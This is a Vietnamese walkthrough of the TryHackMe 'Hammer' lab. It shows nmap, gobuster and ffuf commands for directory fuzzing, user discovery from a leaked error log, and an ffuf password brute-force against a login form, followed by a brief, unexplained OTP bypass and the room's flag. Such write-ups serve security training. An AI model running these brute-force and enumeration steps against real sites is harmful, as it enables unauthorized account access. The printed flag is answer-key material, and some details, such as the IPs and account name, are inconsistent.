# Hammer — TryHackMe Walkthrough

> Mục tiêu: Khai thác luồng xác thực của ứng dụng web để lấy flag.
> **Flag:** `THM{AuthBypass3D}`

---

## 1. Recon — Quét port với Nmap

```bash
nmap -sV -sC 10.48.147.170
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-24 23:12 -0500
Nmap scan report for 10.48.147.170
Host is up (0.20s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 2f:22:dd:86:3f:b3:58:d8:73:e5:d4:29:95:cd:d7:fc (RSA)
|   256 60:31:d2:6b:63:4c:7a:3a:6d:eb:ab:78:40:4c:06:bd (ECDSA)
|   256 e1:c2:22:5c:9f:79:2e:3b:0d:b5:94:af:c7:a5:f8:71 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 13.15 seconds
```

---

## 2. Liệt kê thư mục với Gobuster

```bash
gobuster dir -u http://10.48.139.73:1337 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -t 20
```

```text
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:            http://10.48.139.73:1337
[+] Method:         GET
[+] Threads:        20
[+] Wordlist:       /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
===============================================================
javascript           (Status: 301) [Size: 324] [--> http://10.48.139.73:1337/javascript/]
vendor               (Status: 301) [Size: 320] [--> http://10.48.139.73:1337/vendor/]
phpmyadmin           (Status: 301) [Size: 324] [--> http://10.48.139.73:1337/phpmyadmin/]
server-status        (Status: 403) [Size: 279]
===============================================================
```

> **Nhận xét:** Trang `index.php` chưa đọc được gì đáng chú ý, nhưng trong source có để lại note:
>
> ```html
> <!-- Dev Note: Directory naming convention must be hmr_DIRECTORY_NAME -->
> ```
>
> → Cần sửa lại wordlist/pattern để fuzz các path theo quy ước `hmr_*`.

---

## 3. Fuzz path theo quy ước `hmr_*` với ffuf

```bash
ffuf -u 'http://10.48.139.73:1337/hmr_FUZZ' \
  -w /usr/share/wordlists/dirb/common.txt \
  -mc all -fc 404 -ac -ic -t 20
```

```text
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method    : GET
 :: URL       : http://10.48.139.73:1337/hmr_FUZZ
 :: Wordlist  : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Matcher   : Response status: all
 :: Filter    : Response status: 404
________________________________________________

css      [Status: 301, Size: 321, Words: 20, Lines: 10, Duration: 203ms]
images   [Status: 301, Size: 324, Words: 20, Lines: 10, Duration: 207ms]
js       [Status: 301, Size: 320, Words: 20, Lines: 10, Duration: 225ms]
logs     [Status: 301, Size: 322, Words: 20, Lines: 10, Duration: 249ms]
:: Progress: [4614/4614] :: Job [1/1] :: 99 req/sec :: Duration: [0:00:53] :: Errors: 0 ::
```

**Các thư mục tìm được:** `hmr_css`, `hmr_images`, `hmr_js`, `hmr_logs`

---

## 4. Thu thập thông tin từ `hmr_logs/error.logs`

Truy cập `hmr_logs` thấy có file `error.logs`:

```log
[Mon Aug 19 12:00:01 2024] [core:error] [client 192.168.1.10:56832] AH00124: Request exceeded the limit of 10 internal redirects...
[Mon Aug 19 12:01:22 2024] [authz_core:error] [client 192.168.1.15:45918] AH01630: client denied by server configuration: /var/www/html/
[Mon Aug 19 12:02:34 2024] [authz_core:error] [client 192.168.1.12:37210] AH01631: user tester@hammer.thm: authentication failure for "/restricted-area": Password Mismatch
[Mon Aug 19 12:03:45 2024] [authz_core:error] [client 192.168.1.20:37254] AH01627: client denied by server configuration: /etc/shadow
[Mon Aug 19 12:04:56 2024] [core:error] [client 192.168.1.22:38100] AH00037: Symbolic link not allowed or link target not accessible: /var/www/html/protected
[Mon Aug 19 12:05:07 2024] [authz_core:error] [client 192.168.1.25:46234] AH01627: client denied by server configuration: /home/hammerthm/test.php
[Mon Aug 19 12:06:18 2024] [authz_core:error] [client 192.168.1.30:40232] AH01617: user tester@hammer.thm: authentication failure for "/admin-login": Invalid email address
[Mon Aug 19 12:07:29 2024] [core:error] [client 192.168.1.35:42310] AH00124: Request exceeded the limit of 10 internal redirects...
[Mon Aug 19 12:09:51 2024] [core:error] [client 192.168.1.50:45998] AH00037: Symbolic link not allowed or link target not accessible: /var/www/html/locked-down
```

> **Thông tin rò rỉ:** Định dạng email người dùng là `tester@hammer.thm`.
> → Dùng tài khoản này để thử đăng nhập và brute-force mật khẩu.

---

## 5. Kiểm tra tài khoản ở trang Reset Password

- Thử `tester123@hammer.thm` → báo **Invalid email** ⇒ không dùng để enum tài khoản khác được.
- Thử `tester@hammer.thm` → **được chấp nhận** ⇒ đây là tài khoản hợp lệ để đăng nhập.

→ Tiến hành brute-force mật khẩu cho `tester@hammer.thm`.

---

## 6. Brute-force mật khẩu với ffuf

```bash
ffuf -u 'http://10.48.139.73:1337/index.php' \
  -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -b 'PHPSESSID=7qma4m9lmjj6p98sr5drpbm8a6' \
  -d 'email=tester%40hammer.thm&password=FUZZ' \
  -w /usr/share/wordlists/seclists/Passwords/Common-Credentials/10k-most-common.txt \
  -mc all -fr 'Invalid Email or Password!' \
  -t 1 -rate 5
```

> Brute-force mật khẩu trực tiếp không thành công → chuyển sang **bẻ khóa OTP** ở bước xác thực hai lớp (2FA).

---

## 7. Bypass OTP (2FA) → Đăng nhập thành công

Brute-force / bypass mã OTP của cơ chế đôi mật khẩu → đăng nhập được vào tài khoản **`usertestter`**.

---

## Flag

```text
THM{AuthBypass3D}
```
